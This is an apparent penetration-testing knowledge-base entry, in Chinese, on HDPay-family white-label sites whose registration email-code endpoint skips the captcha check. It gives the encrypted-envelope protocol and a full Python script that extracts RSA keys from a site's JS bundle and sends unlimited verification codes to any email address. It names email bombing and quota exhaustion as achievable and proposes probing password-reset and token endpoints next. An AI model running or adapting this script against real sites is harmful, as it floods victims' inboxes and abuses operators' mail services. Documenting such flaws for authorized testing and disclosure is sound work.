# HDPay 系白标站 emailCode 发码接口缺失图形验证码校验

> 通用化：`<HOST>` 为目标主站，`<email>` 为任意邮箱。密钥/信封参数一律从目标本站 bundle 现取，不要跨站套用。

## 1. 结论

- `POST /api/<随机32位GUID>` 信封内 `path=/auth/register/send/emailCode/<email>`，`params={code:"0000",key:"test"}`（任意假图形码）→ 解密后 `{"code":200,"message":"SUCCESS"}`。
- 阴性对照：同一信封、同一假图形码，`path=/auth/register/send/smsCode/<11位手机号>` → `{"code":500,"message":"图形验证码已过期"}`。
- 因此是**邮件通道独立的校验遗漏**，不是整站图形码未装配。可对任意邮箱无限次触发验证码发送。
- 边界：不构成账号接管（没有可用的验证码 oracle，也拿不到邮件），定级 low；真实影响是邮件轰炸/发信额度消耗，以及为后续枚举提供稳定的发信侧信道。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 目标 | HDPay 系前端（`/pc.html` 通常只有一个 iframe → `/index.html`） |
| 能力 | 能下载 bundle 并从中取 `API_PUBLIC_KEY` / `API_PRIVATE_KEY`（见 kb#39485） |
| 凭据 | 无需账号 / Cookie / Token |
| 网络 | 有 mitm/记录代理时先用一次无信封 GET 对照，排除代理页假 200 |

## 3. 信封协议（服务端硬性要求，缺一即 403）

```
POST https://<HOST>/api/<随机32位GUID>
Content-Type: application/json
reqid: <与明文内 reqid 相同的 GUID>
encrypt-key: base64( RSA_PKCS1v15( API_PUBLIC_KEY, base64(aesKey) ) )

body: base64( AES-256-ECB-PKCS7( aesKey, 明文JSON ) )
```

- `aesKey`：32 位随机字母数字（ASCII 当 key 用）。
- 明文 JSON（本接口实测可用字段）：
  ```json
  {"method":"GET","path":"/auth/register/send/emailCode/<email>","params":{"code":"0000","key":"test"}}
  ```
  同族站点网关若要求完整字段，补齐 `contentType/timestamp/uid/platform/token/reqid/requestId`（照 kb#39485 的 §3.3）。
- 响应：整段 base64，按 128 字节分块用 `API_PRIVATE_KEY` 做 PKCS1_v1_5 解密，拼接后 `urldecode`（`+` 还原成空格）。

## 4. 判据

| 观察 | 结论 |
|---|---|
| emailCode + 假 code/key → `{"code":200,"message":"SUCCESS"}` | 邮件通道未校验图形码，成立 |
| smsCode + 同一假 code/key → `{"code":500,"message":"图形验证码已过期"}` | 图形码门存在于其他通道，证明是通道级遗漏 |
| emailCode 重复多次仍 SUCCESS | 本次未观察到频控（复测需自行确认，不要据此直接断言"无限"） |
| 两个通道都回「已过期」 | 该站已修复或参数名/路径不同，不成立 |

## 5. 参考实现

```python
import json, os, base64, random, string, time, re, uuid, urllib.parse, hashlib
import requests, urllib3
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad
urllib3.disable_warnings()

HOST = "https://<HOST>"
t = open('index.js', encoding='utf-8', errors='ignore').read()
pub_b64  = re.search(r'API_PUBLIC_KEY",?"([^"]+)"',  t).group(1)
priv_b64 = re.search(r'API_PRIVATE_KEY",?"([^"]+)"', t).group(1)
PUB  = RSA.import_key(base64.b64decode(pub_b64))
PRIV = RSA.import_key(base64.b64decode(priv_b64))

def call(path, params=None, method="GET"):
    key   = ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(32))
    reqid = uuid.uuid4().hex.upper()
    payload = {"method": method, "path": path, "params": params or {}}
    body = json.dumps(payload, separators=(',', ':'), ensure_ascii=False)
    enc  = AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(body.encode(), 16))
    ct   = PKCS1_v1_5.new(PUB).encrypt(base64.b64encode(key.encode()))
    r = requests.post(HOST + "/api/" + uuid.uuid4().hex.upper(),
                      data=base64.b64encode(enc).decode(),
                      headers={"Content-Type": "application/json", "reqid": reqid,
                               "encrypt-key": base64.b64encode(ct).decode(),
                               "User-Agent": "Mozilla/5.0"},
                      verify=False, timeout=25, proxies=None)
    raw = base64.b64decode((r.text or "").strip() or b"")
    if not raw or len(raw) % 128 == 0 and PRIV.size_in_bits() == 1024:
        ci = PKCS1_v1_5.new(PRIV)
        pt = b"".join(ci.decrypt(raw[i:i+128], b"__FAIL__") for i in range(0, len(raw), 128))
        return {"status": r.status_code,
                "decrypted": urllib.parse.unquote(pt.decode(errors="replace").replace("+", "%20"))[:800]}
    return {"status": r.status_code, "raw": r.text[:300]}

if __name__ == "__main__":
    print("target :", call("/auth/register/send/emailCode/a@b.com", {"code": "0000", "key": "test"}))
    print("control:", call("/auth/register/send/smsCode/13800000000", {"code": "0000", "key": "test"}))
```

注：上面按本环境响应用 1024-bit 私钥分块解密；换站必须重新读私钥位数，不要写死。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 `H5非法请求` / `错误请求-10` | 没带信封、AES 用了 CBC/带 IV、`encrypt-key` 传了 JSEncrypt 的 hex 而非 base64 |
| 200 但 body 是 HTML / 挑不出 base64 | bundle hash 过期打到 SPA 兜底；回 `/index.html` 重取真实文件名 |
| 解密出哨兵或长度不是 128 倍数 | 密钥已轮换（每站现取）或响应根本不是 RSA 密文 |
| 解出乱码 | 漏 `urldecode` |
| emailCode 回「图形验证码已过期」 | 已修复，或 code/key 字段名不同（去 bundle 里看该接口的真实参数） |

## 7. 影响与后续

- 直接可做：对任意邮箱批量发码（邮件轰炸、消耗短信/邮件服务商额度、给受害者制造噪声）。
- 不成立：拿此接口做账号枚举（响应恒 SUCCESS，无存在性差异）、账号接管。
- 若要升级：把同一信封下的 `/auth/register/reset/password`、`/auth/oauth/token`（password grant）一并纳入测试面，但那属于写操作/凭据强度验证，须单独授权。